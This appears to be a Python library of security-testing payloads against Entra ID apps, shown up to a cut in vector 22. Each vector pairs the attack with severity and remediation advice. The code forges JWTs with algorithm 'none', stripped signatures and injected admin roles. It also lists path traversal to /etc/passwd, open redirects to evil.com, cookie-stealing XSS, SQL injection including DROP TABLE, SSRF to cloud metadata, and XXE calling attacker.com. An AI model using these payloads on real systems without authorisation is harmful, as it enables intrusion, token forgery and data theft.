"""
Fuzzing Payloads Library for Entra ID Security Testing

This module implements 30 attack vectors organized in 3 categories:
1. Token Manipulation (10 vectors)
2. Endpoint Fuzzing (10 vectors)
3. Business Logic (10 vectors)

Each payload includes:
- Clear description and severity classification
- Expected vulnerable behavior
- Remediation guidance
- Customization support per target
"""

import base64
import json
import uuid
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from enum import Enum
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import quote, urlencode


class Severity(Enum):
    """Vulnerability severity levels"""
    CRITICAL = "critical"
    HIGH = "high"
    MEDIUM = "medium"
    LOW = "low"
    INFO = "info"


@dataclass
class PayloadResult:
    """Result of a payload generation"""
    vector_id: int
    name: str
    description: str
    severity: Severity
    payload: Dict[str, Any]
    expected_vulnerable_behavior: str
    remediation: str
    category: str
    custom_params: Dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> Dict[str, Any]:
        """Convert to dictionary for serialization"""
        return {
            "vector_id": self.vector_id,
            "name": self.name,
            "description": self.description,
            "severity": self.severity.value,
            "payload": self.payload,
            "expected_vulnerable_behavior": self.expected_vulnerable_behavior,
            "remediation": self.remediation,
            "category": self.category,
            "custom_params": self.custom_params,
        }


class PayloadGenerator:
    """Base class for payload generators"""

    def __init__(self, target_url: str, custom_config: Optional[Dict[str, Any]] = None):
        """
        Initialize payload generator
        
        Args:
            target_url: Target URL for testing
            custom_config: Custom configuration parameters
        """
        self.target_url = target_url
        self.config = custom_config or {}

    def generate_all(self) -> List[PayloadResult]:
        """Generate all payloads for this category"""
        raise NotImplementedError("Subclasses must implement generate_all()")


class TokenManipulationPayloads(PayloadGenerator):
    """
    Token Manipulation Attack Vectors (Vectors 1-10)
    
    Tests for weak JWT token validation in Entra ID implementations.
    These vectors target common token validation vulnerabilities.
    """

    def __init__(
        self,
        target_url: str,
        original_token: Optional[str] = None,
        custom_config: Optional[Dict[str, Any]] = None
    ):
        """
        Initialize token manipulation payloads
        
        Args:
            target_url: Target URL for testing
            original_token: Original JWT token to manipulate
            custom_config: Custom configuration parameters
        """
        super().__init__(target_url, custom_config)
        self.original_token = original_token

    def _decode_token(self, token: str) -> Tuple[Dict, Dict, str]:
        """
        Decode JWT token without verification
        
        Returns:
            Tuple of (header, payload, signature)
        """
        parts = token.split('.')
        if len(parts) != 3:
            raise ValueError("Invalid JWT token format")
        
        header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
        payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
        signature = parts[2]
        
        return header, payload, signature

    def _encode_token(self, header: Dict, payload: Dict, signature: str = "") -> str:
        """
        Encode JWT token
        
        Args:
            header: JWT header
            payload: JWT payload
            signature: JWT signature (can be empty or manipulated)
            
        Returns:
            Encoded JWT token
        """
        header_b64 = base64.urlsafe_b64encode(
            json.dumps(header).encode()
        ).decode().rstrip('=')
        
        payload_b64 = base64.urlsafe_b64encode(
            json.dumps(payload).encode()
        ).decode().rstrip('=')
        
        return f"{header_b64}.{payload_b64}.{signature}"

    def vector_1_modified_tid(self) -> PayloadResult:
        """
        Vector 1: Modified 'tid' (Tenant ID) claim
        
        Tests if the application validates tenant context properly.
        Modifying the tenant ID can lead to cross-tenant data access.
        """
        if not self.original_token:
            payload = {
                "tid": str(uuid.uuid4()),
                "note": "Tenant ID modified to arbitrary GUID"
            }
        else:
            header, claims, signature = self._decode_token(self.original_token)
            original_tid = claims.get('tid', 'unknown')
            claims['tid'] = str(uuid.uuid4())
            payload = {
                "token": self._encode_token(header, claims, signature),
                "original_tid": original_tid,
                "modified_tid": claims['tid']
            }

        return PayloadResult(
            vector_id=1,
            name="Modified Tenant ID (tid) Claim",
            description="Modifies the tenant ID claim to test cross-tenant isolation",
            severity=Severity.CRITICAL,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application accepts the token and grants access to resources "
                "from a different tenant, bypassing tenant isolation"
            ),
            remediation=(
                "1. Always validate the 'tid' claim matches expected tenant\n"
                "2. Verify token issuer includes correct tenant ID\n"
                "3. Implement strict tenant context enforcement\n"
                "4. Use Azure AD tenant validation middleware\n"
                "5. Reject tokens with unexpected tenant IDs"
            ),
            category="Token Manipulation"
        )

    def vector_2_modified_aud(self) -> PayloadResult:
        """
        Vector 2: Modified 'aud' (Audience) claim
        
        Tests if the application validates the intended audience.
        """
        if not self.original_token:
            payload = {
                "aud": "api://malicious-app-id",
                "note": "Audience modified to unauthorized app"
            }
        else:
            header, claims, signature = self._decode_token(self.original_token)
            original_aud = claims.get('aud', 'unknown')
            claims['aud'] = f"api://{uuid.uuid4()}"
            payload = {
                "token": self._encode_token(header, claims, signature),
                "original_aud": original_aud,
                "modified_aud": claims['aud']
            }

        return PayloadResult(
            vector_id=2,
            name="Modified Audience (aud) Claim",
            description="Modifies the audience claim to bypass authorization checks",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application accepts token intended for different audience, "
                "potentially allowing unauthorized access to API resources"
            ),
            remediation=(
                "1. Strictly validate 'aud' claim matches your application ID\n"
                "2. Reject tokens with unexpected audience values\n"
                "3. Use MSAL/ADAL libraries with proper audience validation\n"
                "4. Configure token validation middleware correctly\n"
                "5. Never skip audience validation in production"
            ),
            category="Token Manipulation"
        )

    def vector_3_modified_iss(self) -> PayloadResult:
        """
        Vector 3: Modified 'iss' (Issuer) claim
        
        Tests if the application validates the token issuer.
        """
        if not self.original_token:
            payload = {
                "iss": "https://malicious-issuer.com/tenant-id/v2.0",
                "note": "Issuer modified to malicious endpoint"
            }
        else:
            header, claims, signature = self._decode_token(self.original_token)
            original_iss = claims.get('iss', 'unknown')
            claims['iss'] = "https://attacker.com/fake-tenant/v2.0"
            payload = {
                "token": self._encode_token(header, claims, signature),
                "original_iss": original_iss,
                "modified_iss": claims['iss']
            }

        return PayloadResult(
            vector_id=3,
            name="Modified Issuer (iss) Claim",
            description="Modifies the issuer claim to test token origin validation",
            severity=Severity.CRITICAL,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application accepts tokens from untrusted issuers, "
                "allowing token forgery attacks"
            ),
            remediation=(
                "1. Validate 'iss' claim matches login.microsoftonline.com\n"
                "2. Use OIDC discovery to fetch trusted issuer URLs\n"
                "3. Implement issuer whitelist validation\n"
                "4. Reject tokens from unknown issuers\n"
                "5. Use Microsoft Identity Web for automatic issuer validation"
            ),
            category="Token Manipulation"
        )

    def vector_4_removed_signature(self) -> PayloadResult:
        """
        Vector 4: Removed Signature
        
        Tests if the application validates token signature.
        """
        if not self.original_token:
            payload = {
                "token": "eyJhbGciOiJub25lIn0.eyJzdWIiOiIxMjM0NTY3ODkwIn0.",
                "note": "Token with no signature"
            }
        else:
            header, claims, signature = self._decode_token(self.original_token)
            payload = {
                "token": self._encode_token(header, claims, ""),
                "note": "Signature removed from original token"
            }

        return PayloadResult(
            vector_id=4,
            name="Removed Token Signature",
            description="Removes the signature component to test signature validation",
            severity=Severity.CRITICAL,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application accepts unsigned tokens, allowing complete "
                "token forgery without cryptographic validation"
            ),
            remediation=(
                "1. Always verify token signatures using public keys\n"
                "2. Fetch signing keys from Azure AD JWKS endpoint\n"
                "3. Never skip signature verification\n"
                "4. Use established JWT libraries (PyJWT, MSAL)\n"
                "5. Implement proper key rotation handling"
            ),
            category="Token Manipulation"
        )

    def vector_5_algorithm_none(self) -> PayloadResult:
        """
        Vector 5: Algorithm Changed to 'none'
        
        Tests for algorithm confusion vulnerability.
        """
        if not self.original_token:
            header = {"alg": "none", "typ": "JWT"}
            claims = {
                "sub": "attacker@example.com",
                "aud": "api://target-app",
                "iss": "https://login.microsoftonline.com/tenant/v2.0"
            }
            payload = {
                "token": self._encode_token(header, claims, ""),
                "note": "Algorithm set to 'none'"
            }
        else:
            header, claims, signature = self._decode_token(self.original_token)
            original_alg = header.get('alg', 'unknown')
            header['alg'] = 'none'
            payload = {
                "token": self._encode_token(header, claims, ""),
                "original_alg": original_alg,
                "modified_alg": "none"
            }

        return PayloadResult(
            vector_id=5,
            name="Algorithm Confusion - 'none' Algorithm",
            description="Changes JWT algorithm to 'none' to bypass signature verification",
            severity=Severity.CRITICAL,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application accepts tokens with 'none' algorithm, "
                "treating them as valid without signature verification"
            ),
            remediation=(
                "1. Explicitly reject 'none' algorithm in JWT validation\n"
                "2. Enforce algorithm whitelist (RS256, RS384, RS512)\n"
                "3. Use JWT libraries with secure defaults\n"
                "4. Never allow algorithm to be specified in token header alone\n"
                "5. Configure MSAL/ADAL to reject 'none' algorithm"
            ),
            category="Token Manipulation"
        )

    def vector_6_extended_exp(self) -> PayloadResult:
        """
        Vector 6: Extended 'exp' (Expiration) claim
        
        Tests if expiration time is properly validated.
        """
        future_exp = int((datetime.utcnow() + timedelta(days=365)).timestamp())
        
        if not self.original_token:
            payload = {
                "exp": future_exp,
                "note": "Expiration extended by 1 year"
            }
        else:
            header, claims, signature = self._decode_token(self.original_token)
            original_exp = claims.get('exp', 0)
            claims['exp'] = future_exp
            payload = {
                "token": self._encode_token(header, claims, signature),
                "original_exp": original_exp,
                "modified_exp": future_exp,
                "original_exp_datetime": datetime.fromtimestamp(original_exp).isoformat() if original_exp else None,
                "modified_exp_datetime": datetime.fromtimestamp(future_exp).isoformat()
            }

        return PayloadResult(
            vector_id=6,
            name="Extended Expiration Time",
            description="Extends token expiration to test expiry validation",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application accepts tokens with modified expiration times, "
                "allowing indefinite token reuse and replay attacks"
            ),
            remediation=(
                "1. Always validate 'exp' claim against current time\n"
                "2. Reject expired tokens immediately\n"
                "3. Implement server-side expiration checks\n"
                "4. Don't rely solely on client-side validation\n"
                "5. Use short-lived tokens (1 hour or less)\n"
                "6. Implement token refresh mechanisms properly"
            ),
            category="Token Manipulation"
        )

    def vector_7_admin_role_injection(self) -> PayloadResult:
        """
        Vector 7: Admin Role Injection
        
        Tests privilege escalation via roles claim modification.
        """
        admin_roles = [
            "Admin",
            "GlobalAdministrator",
            "Application.ReadWrite.All",
            "Directory.ReadWrite.All",
            "RoleManagement.ReadWrite.Directory"
        ]
        
        if not self.original_token:
            payload = {
                "roles": admin_roles,
                "note": "Admin roles injected into claims"
            }
        else:
            header, claims, signature = self._decode_token(self.original_token)
            original_roles = claims.get('roles', [])
            claims['roles'] = admin_roles
            payload = {
                "token": self._encode_token(header, claims, signature),
                "original_roles": original_roles,
                "injected_roles": admin_roles
            }

        return PayloadResult(
            vector_id=7,
            name="Admin Role Injection",
            description="Injects administrative roles into token claims",
            severity=Severity.CRITICAL,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application grants elevated privileges based on modified roles claim, "
                "allowing unauthorized administrative actions"
            ),
            remediation=(
                "1. Verify token signature before trusting claims\n"
                "2. Validate roles against backend authorization system\n"
                "3. Don't rely solely on JWT claims for authorization\n"
                "4. Implement server-side role verification\n"
                "5. Use Azure AD app roles with proper assignment\n"
                "6. Query Graph API to verify actual user roles"
            ),
            category="Token Manipulation"
        )

    def vector_8_scope_elevation(self) -> PayloadResult:
        """
        Vector 8: Scope Elevation
        
        Tests permission escalation via scope modification.
        """
        elevated_scopes = [
            "User.Read.All",
            "User.ReadWrite.All",
            "Directory.Read.All",
            "Directory.ReadWrite.All",
            "Mail.ReadWrite",
            "Calendars.ReadWrite"
        ]
        
        if not self.original_token:
            payload = {
                "scp": " ".join(elevated_scopes),
                "note": "Scopes elevated to read/write all"
            }
        else:
            header, claims, signature = self._decode_token(self.original_token)
            original_scp = claims.get('scp', '')
            claims['scp'] = " ".join(elevated_scopes)
            payload = {
                "token": self._encode_token(header, claims, signature),
                "original_scp": original_scp,
                "elevated_scp": claims['scp']
            }

        return PayloadResult(
            vector_id=8,
            name="Scope Elevation Attack",
            description="Elevates OAuth scopes to gain additional permissions",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application grants access to resources beyond original permissions, "
                "allowing unauthorized data access"
            ),
            remediation=(
                "1. Validate scopes match consented permissions\n"
                "2. Implement least-privilege principle\n"
                "3. Check scopes on every API call\n"
                "4. Use incremental consent for sensitive operations\n"
                "5. Verify token signature before trusting scopes\n"
                "6. Audit scope usage regularly"
            ),
            category="Token Manipulation"
        )

    def vector_9_cross_tenant_reuse(self) -> PayloadResult:
        """
        Vector 9: Cross-Tenant Token Reuse
        
        Tests if tokens from one tenant work in another.
        """
        payload = {
            "scenario": "Use token from Tenant A to access Tenant B resources",
            "tenant_a_token": self.original_token if self.original_token else "<token-from-tenant-a>",
            "target_tenant_b": str(uuid.uuid4()),
            "note": "Testing tenant isolation boundaries"
        }

        return PayloadResult(
            vector_id=9,
            name="Cross-Tenant Token Reuse",
            description="Attempts to use token from one tenant in another tenant context",
            severity=Severity.CRITICAL,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application accepts tokens from different tenants, "
                "breaking multi-tenant isolation and allowing data leakage"
            ),
            remediation=(
                "1. Validate 'tid' claim matches expected tenant\n"
                "2. Implement strict tenant context checks\n"
                "3. Use tenant-specific resource IDs\n"
                "4. Enforce tenant boundaries at data layer\n"
                "5. Never trust tenant ID from requests alone\n"
                "6. Implement defense-in-depth tenant validation"
            ),
            category="Token Manipulation"
        )

    def vector_10_expired_token_replay(self) -> PayloadResult:
        """
        Vector 10: Expired Token Replay
        
        Tests if expired tokens are accepted.
        """
        past_exp = int((datetime.utcnow() - timedelta(days=30)).timestamp())
        
        if not self.original_token:
            payload = {
                "exp": past_exp,
                "note": "Token expired 30 days ago"
            }
        else:
            header, claims, signature = self._decode_token(self.original_token)
            original_exp = claims.get('exp', 0)
            claims['exp'] = past_exp
            payload = {
                "token": self._encode_token(header, claims, signature),
                "original_exp": original_exp,
                "expired_exp": past_exp,
                "expired_datetime": datetime.fromtimestamp(past_exp).isoformat()
            }

        return PayloadResult(
            vector_id=10,
            name="Expired Token Replay",
            description="Replays expired tokens to test expiration validation",
            severity=Severity.MEDIUM,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application accepts expired tokens, allowing unauthorized "
                "access after token expiration"
            ),
            remediation=(
                "1. Always validate 'exp' claim against current UTC time\n"
                "2. Implement server-side time validation\n"
                "3. Use NTP for accurate time synchronization\n"
                "4. Add clock skew tolerance (max 5 minutes)\n"
                "5. Log expired token usage attempts\n"
                "6. Implement token revocation mechanisms"
            ),
            category="Token Manipulation"
        )

    def generate_all(self) -> List[PayloadResult]:
        """Generate all token manipulation payloads"""
        return [
            self.vector_1_modified_tid(),
            self.vector_2_modified_aud(),
            self.vector_3_modified_iss(),
            self.vector_4_removed_signature(),
            self.vector_5_algorithm_none(),
            self.vector_6_extended_exp(),
            self.vector_7_admin_role_injection(),
            self.vector_8_scope_elevation(),
            self.vector_9_cross_tenant_reuse(),
            self.vector_10_expired_token_replay(),
        ]


class EndpointFuzzingPayloads(PayloadGenerator):
    """
    Endpoint Fuzzing Attack Vectors (Vectors 11-20)
    
    Tests for endpoint-level vulnerabilities in OAuth/OIDC flows
    and SAML implementations.
    """

    def vector_11_path_traversal(self) -> PayloadResult:
        """
        Vector 11: Path Traversal in Callback URLs
        
        Tests for directory traversal vulnerabilities.
        """
        traversal_payloads = [
            "/../../../etc/passwd",
            "/..%2f..%2f..%2fetc%2fpasswd",
            "/callback/../admin",
            "/callback/..%252f..%252fadmin",
            "/.%2e/.%2e/.%2e/admin",
            "/callback;/../../admin"
        ]
        
        payload = {
            "redirect_uri_variations": [
                f"{self.target_url}{path}" for path in traversal_payloads
            ],
            "state": "test-state",
            "note": "Path traversal attempts in redirect_uri"
        }

        return PayloadResult(
            vector_id=11,
            name="Path Traversal in Callback URLs",
            description="Tests for path traversal vulnerabilities in OAuth callbacks",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application accepts malformed redirect URIs with path traversal, "
                "potentially exposing sensitive files or admin endpoints"
            ),
            remediation=(
                "1. Implement strict redirect URI validation\n"
                "2. Use exact string matching for redirect URIs\n"
                "3. Reject URIs with path traversal patterns\n"
                "4. Normalize URLs before validation\n"
                "5. Maintain whitelist of allowed redirect URIs\n"
                "6. Use URL parsing libraries to detect manipulation"
            ),
            category="Endpoint Fuzzing"
        )

    def vector_12_open_redirect(self) -> PayloadResult:
        """
        Vector 12: Open Redirect via redirect_uri
        
        Tests for open redirect vulnerabilities.
        """
        malicious_redirects = [
            "https://evil.com",
            f"{self.target_url}@evil.com",
            f"{self.target_url}.evil.com",
            "https://evil.com?target=" + self.target_url,
            "javascript:alert(document.domain)",
            "data:text/html,<script>alert('XSS')</script>",
            f"{self.target_url}\\\\evil.com",
            "/\\evil.com"
        ]
        
        payload = {
            "redirect_uri_attacks": malicious_redirects,
            "state": "test-state",
            "response_type": "code",
            "note": "Open redirect vulnerability testing"
        }

        return PayloadResult(
            vector_id=12,
            name="Open Redirect via redirect_uri",
            description="Tests for open redirect vulnerabilities in OAuth flow",
            severity=Severity.MEDIUM,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application redirects to arbitrary external URLs, enabling "
                "phishing attacks and authorization code theft"
            ),
            remediation=(
                "1. Validate redirect_uri against pre-registered URIs\n"
                "2. Use exact matching, not substring matching\n"
                "3. Reject URLs with @ or \\\\ characters\n"
                "4. Validate URL scheme (only https)\n"
                "5. Check domain against whitelist\n"
                "6. Implement PKCE for additional protection"
            ),
            category="Endpoint Fuzzing"
        )

    def vector_13_xss_in_state(self) -> PayloadResult:
        """
        Vector 13: XSS in State Parameter
        
        Tests for XSS vulnerabilities in OAuth state parameter.
        """
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert(document.cookie)",
            "<svg onload=alert('XSS')>",
            "\"><script>alert(String.fromCharCode(88,83,83))</script>",
            "<iframe src=javascript:alert('XSS')>",
            "<body onload=alert('XSS')>",
            "'-alert('XSS')-'",
            "\";alert('XSS');//"
        ]
        
        payload = {
            "state_variations": xss_payloads,
            "redirect_uri": f"{self.target_url}/callback",
            "note": "XSS injection attempts in state parameter"
        }

        return PayloadResult(
            vector_id=13,
            name="XSS in State Parameter",
            description="Injects XSS payloads into OAuth state parameter",
            severity=Severity.MEDIUM,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application reflects state parameter without sanitization, "
                "allowing JavaScript execution in user's browser"
            ),
            remediation=(
                "1. Encode/escape state parameter before reflecting\n"
                "2. Use Content-Security-Policy headers\n"
                "3. Store state server-side, use only opaque identifiers\n"
                "4. Validate state format (e.g., UUID only)\n"
                "5. Never trust client-provided data\n"
                "6. Use HTML encoding for output"
            ),
            category="Endpoint Fuzzing"
        )

    def vector_14_csrf_missing_state(self) -> PayloadResult:
        """
        Vector 14: CSRF via Missing State
        
        Tests for CSRF vulnerabilities when state parameter is missing.
        """
        payload = {
            "authorization_url": f"{self.target_url}/oauth/authorize",
            "params_without_state": {
                "client_id": str(uuid.uuid4()),
                "redirect_uri": f"{self.target_url}/callback",
                "response_type": "code",
                "scope": "openid profile email"
            },
            "note": "CSRF attack by omitting state parameter"
        }

        return PayloadResult(
            vector_id=14,
            name="CSRF via Missing State Parameter",
            description="Tests CSRF protection by omitting state parameter",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application accepts OAuth flow without state validation, "
                "allowing CSRF attacks and account takeover"
            ),
            remediation=(
                "1. Make state parameter mandatory\n"
                "2. Validate state on callback\n"
                "3. Use cryptographically random state values\n"
                "4. Bind state to user session\n"
                "5. Implement PKCE for additional CSRF protection\n"
                "6. Reject requests without valid state"
            ),
            category="Endpoint Fuzzing"
        )

    def vector_15_sql_injection(self) -> PayloadResult:
        """
        Vector 15: SQL Injection in Custom Claims
        
        Tests for SQL injection vulnerabilities.
        """
        sql_payloads = [
            "' OR '1'='1",
            "admin'--",
            "' OR '1'='1' /*",
            "'; DROP TABLE users; --",
            "' UNION SELECT NULL, NULL, NULL--",
            "1' AND 1=1--",
            "' OR 'a'='a",
            "admin' OR '1'='1'#",
            "') OR ('1'='1"
        ]
        
        payload = {
            "claim_injection_points": {
                "email": sql_payloads[0],
                "username": sql_payloads[1],
                "tenant_id": sql_payloads[2],
                "custom_claim": sql_payloads[3]
            },
            "all_payloads": sql_payloads,
            "note": "SQL injection attempts in custom claims"
        }

        return PayloadResult(
            vector_id=15,
            name="SQL Injection in Custom Claims",
            description="Tests for SQL injection via custom claim values",
            severity=Severity.CRITICAL,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application uses JWT claims directly in SQL queries without "
                "parameterization, allowing database compromise"
            ),
            remediation=(
                "1. Use parameterized queries/prepared statements\n"
                "2. Never concatenate user input into SQL\n"
                "3. Validate and sanitize all claims\n"
                "4. Use ORM frameworks with proper escaping\n"
                "5. Implement input validation whitelist\n"
                "6. Apply principle of least privilege to database accounts"
            ),
            category="Endpoint Fuzzing"
        )

    def vector_16_ssrf_tenant_id(self) -> PayloadResult:
        """
        Vector 16: SSRF via Tenant ID
        
        Tests for SSRF vulnerabilities in tenant ID processing.
        """
        ssrf_payloads = [
            "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://localhost:8080/admin",
            "http://127.0.0.1:6379/",
            "file:///etc/passwd",
            "http://[::1]:8080/",
            "http://0.0.0.0:3000/",
            "http://internal-service.local/api"
        ]
        
        payload = {
            "tenant_id_ssrf_attempts": ssrf_payloads,
            "note": "SSRF payloads injected via tenant_id parameter"
        }

        return PayloadResult(
            vector_id=16,
            name="SSRF via Tenant ID Parameter",
            description="Tests for SSRF by injecting URLs into tenant ID",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application makes HTTP requests to attacker-controlled URLs "
                "when processing tenant_id, exposing internal resources"
            ),
            remediation=(
                "1. Validate tenant_id format (UUID only)\n"
                "2. Never use tenant_id in URL construction\n"
                "3. Use whitelist for allowed tenant IDs\n"
                "4. Implement network segmentation\n"
                "5. Disable unnecessary URL schemes (file, gopher)\n"
                "6. Use metadata service protections (AWS IMDSv2)"
            ),
            category="Endpoint Fuzzing"
        )

    def vector_17_xxe_saml(self) -> PayloadResult:
        """
        Vector 17: XXE in SAML Responses
        
        Tests for XML External Entity vulnerabilities in SAML.
        """
        xxe_payloads = [
            """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<samlp:Response>&xxe;</samlp:Response>""",
            """<?xml version="1.0"?>
<!DOCTYPE data [<!ENTITY xxe SYSTEM "http://attacker.com/xxe">]>
<samlp:Response>&xxe;</samlp:Response>""",
            """<?xml version="1.0"?>
<!DOCTYPE data [<!ENTITY xxe SYSTEM "expect://id">]>
<samlp:Response>&xxe;</samlp:Response>"""
        ]
        
        payload = {
            "xxe_payloads": xxe_payloads,
            "target_endpoint": f"{self.target_url}/saml/acs",
            "note": "XXE injection in SAML responses"
        }

        return PayloadResult(
            vector_id=17,
            name="XXE in SAML Responses",
            description="Tests for XML External Entity injection in SAML",
            severity=Severity.CRITICAL,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application parses SAML XML without disabling external entities, "
                "allowing file disclosure and SSRF"
            ),
            remediation=(
                "1. Disable XML external entity processing\n"
                "2. Use secure XML parser configuration\n"
                "3. Disable DTD processing entirely\n"
                "4. Update XML libraries to latest versions\n"
                "5. Validate SAML responses properly\n"
                "6. Use SAML libraries with secure defaults"
            ),
            category="Endpoint Fuzzing"
        )

    def vector_18_parameter_pollution(self) -> PayloadResult:
        """
        Vector 18: Parameter Pollution (Multiple tenant_id)
        
        Tests HTTP parameter pollution vulnerabilities.
        """
        payload = {
            "polluted_request": {
                "tenant_id": [
                    "legitimate-tenant-id",
                    "attacker-tenant-id"
                ],
                "client_id": [
                    str(uuid.uuid4()),
                    str(uuid.uuid4())
                ],
                "scope": [
                    "User.Read",
                    "User.Read.All Directory.Read.All"
                ]
            },
            "query_string": (
                "tenant_id=legitimate-tenant-id&tenant_id=attacker-tenant-id"
                "&scope=User.Read&scope=User.Read.All"
            ),
            "note": "HTTP parameter pollution attack"
        }

        return PayloadResult(
            vector_id=18,
            name="HTTP Parameter Pollution",
            description="Tests parameter pollution with multiple tenant_id values",
            severity=Severity.MEDIUM,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application processes parameters inconsistently, potentially "
                "bypassing security checks or escalating permissions"
            ),
            remediation=(
                "1. Reject requests with duplicate parameters\n"
                "2. Define explicit parameter handling rules\n"
                "3. Validate parameter counts\n"
                "4. Use consistent parameter parsing\n"
                "5. Log parameter pollution attempts\n"
                "6. Document expected parameter behavior"
            ),
            category="Endpoint Fuzzing"
        )

    def vector_19_http_verb_tampering(self) -> PayloadResult:
        """
        Vector 19: HTTP Verb Tampering
        
        Tests for verb tampering to bypass security controls.
        """
        payload = {
            "endpoint": f"{self.target_url}/api/users",
            "verb_variations": {
                "normal": "POST",
                "tampered": ["HEAD", "OPTIONS", "TRACE", "TRACK", "PUT", "DELETE", "PATCH"]
            },
            "note": "HTTP verb tampering to bypass authorization"
        }

        return PayloadResult(
            vector_id=19,
            name="HTTP Verb Tampering",
            description="Tests security controls with unexpected HTTP methods",
            severity=Severity.MEDIUM,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application bypasses authorization checks for non-standard "
                "HTTP methods, allowing unauthorized actions"
            ),
            remediation=(
                "1. Implement method-specific authorization\n"
                "2. Explicitly whitelist allowed HTTP methods\n"
                "3. Return 405 Method Not Allowed for unsupported methods\n"
                "4. Apply security checks consistently across all methods\n"
                "5. Disable dangerous methods (TRACE, TRACK)\n"
                "6. Use method-aware middleware"
            ),
            category="Endpoint Fuzzing"
        )

    def vector_20_content_type_confusion(self) -> PayloadResult:
        """
        Vector 20: Content-Type Confusion Attacks
        
        Tests for content-type confusion vulnerabilities.
        """
        payload = {
            "content_type_variations": [
                "application/json",
                "application/x-www-form-urlencoded",
                "multipart/form-data",
                "text/xml",
                "application/xml",
                "text/plain",
                "application/json; charset=utf-7",
                "application/x-json"
            ],
            "test_data": {
                "json": '{"tid": "malicious-tenant"}',
                "xml": '<tenant>malicious-tenant</tenant>',
                "form": 'tid=malicious-tenant'
            },
            "note": "Content-type confusion to bypass validation"
        }

        return PayloadResult(
            vector_id=20,
            name="Content-Type Confusion",
            description="Tests parser confusion with mismatched content types",
            severity=Severity.MEDIUM,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application processes requests differently based on content-type, "
                "potentially bypassing validation or security controls"
            ),
            remediation=(
                "1. Strictly validate Content-Type header\n"
                "2. Reject unexpected content types\n"
                "3. Use single parser per content type\n"
                "4. Validate charset parameters\n"
                "5. Implement consistent request parsing\n"
                "6. Log content-type mismatches"
            ),
            category="Endpoint Fuzzing"
        )

    def generate_all(self) -> List[PayloadResult]:
        """Generate all endpoint fuzzing payloads"""
        return [
            self.vector_11_path_traversal(),
            self.vector_12_open_redirect(),
            self.vector_13_xss_in_state(),
            self.vector_14_csrf_missing_state(),
            self.vector_15_sql_injection(),
            self.vector_16_ssrf_tenant_id(),
            self.vector_17_xxe_saml(),
            self.vector_18_parameter_pollution(),
            self.vector_19_http_verb_tampering(),
            self.vector_20_content_type_confusion(),
        ]


class BusinessLogicPayloads(PayloadGenerator):
    """
    Business Logic Attack Vectors (Vectors 21-30)
    
    Tests for business logic vulnerabilities specific to
    Entra ID and multi-tenant applications.
    """

    def vector_21_app_id_enumeration(self) -> PayloadResult:
        """
        Vector 21: App ID Enumeration
        
        Tests for application ID enumeration vulnerabilities.
        """
        # Generate realistic-looking UUIDs for testing
        sample_app_ids = [str(uuid.uuid4()) for _ in range(10)]
        
        # Well-known Microsoft app IDs for testing
        known_app_ids = [
            "00000003-0000-0000-c000-000000000000",  # Microsoft Graph
            "00000002-0000-0000-c000-000000000000",  # Office 365
            "89bee1f7-5e6e-4d8a-9f3d-ecd601259da7",  # Office 365 Management
        ]
        
        payload = {
            "enumeration_targets": sample_app_ids + known_app_ids,
            "method": "Sequential GUID probing",
            "endpoint": f"{self.target_url}/oauth/authorize",
            "note": "App ID enumeration for reconnaissance"
        }

        return PayloadResult(
            vector_id=21,
            name="Application ID Enumeration",
            description="Enumerates valid application IDs through brute force",
            severity=Severity.LOW,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application reveals which app IDs are valid through different "
                "error messages or response times, aiding reconnaissance"
            ),
            remediation=(
                "1. Return consistent error messages for invalid app IDs\n"
                "2. Implement rate limiting on authorization endpoints\n"
                "3. Use constant-time comparisons\n"
                "4. Log enumeration attempts\n"
                "5. Don't expose app ID in public documentation unnecessarily\n"
                "6. Implement CAPTCHA for repeated failed attempts"
            ),
            category="Business Logic"
        )

    def vector_22_tenant_enumeration(self) -> PayloadResult:
        """
        Vector 22: Tenant ID Enumeration
        
        Tests for tenant enumeration vulnerabilities.
        """
        sample_tenant_ids = [str(uuid.uuid4()) for _ in range(10)]
        
        payload = {
            "tenant_enumeration": sample_tenant_ids,
            "methods": [
                "OpenID configuration endpoint probing",
                "Login error message analysis",
                "Timing attack on authentication",
                "Certificate transparency logs"
            ],
            "note": "Tenant ID discovery for multi-tenant apps"
        }

        return PayloadResult(
            vector_id=22,
            name="Tenant ID Enumeration",
            description="Enumerates valid tenant IDs through various techniques",
            severity=Severity.LOW,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application leaks tenant existence through error messages, "
                "timing differences, or publicly accessible metadata"
            ),
            remediation=(
                "1. Use generic error messages\n"
                "2. Implement consistent response times\n"
                "3. Avoid exposing tenant IDs in URLs\n"
                "4. Rate limit authentication attempts\n"
                "5. Don't reveal tenant existence in public endpoints\n"
                "6. Use tenant-agnostic authentication flows"
            ),
            category="Business Logic"
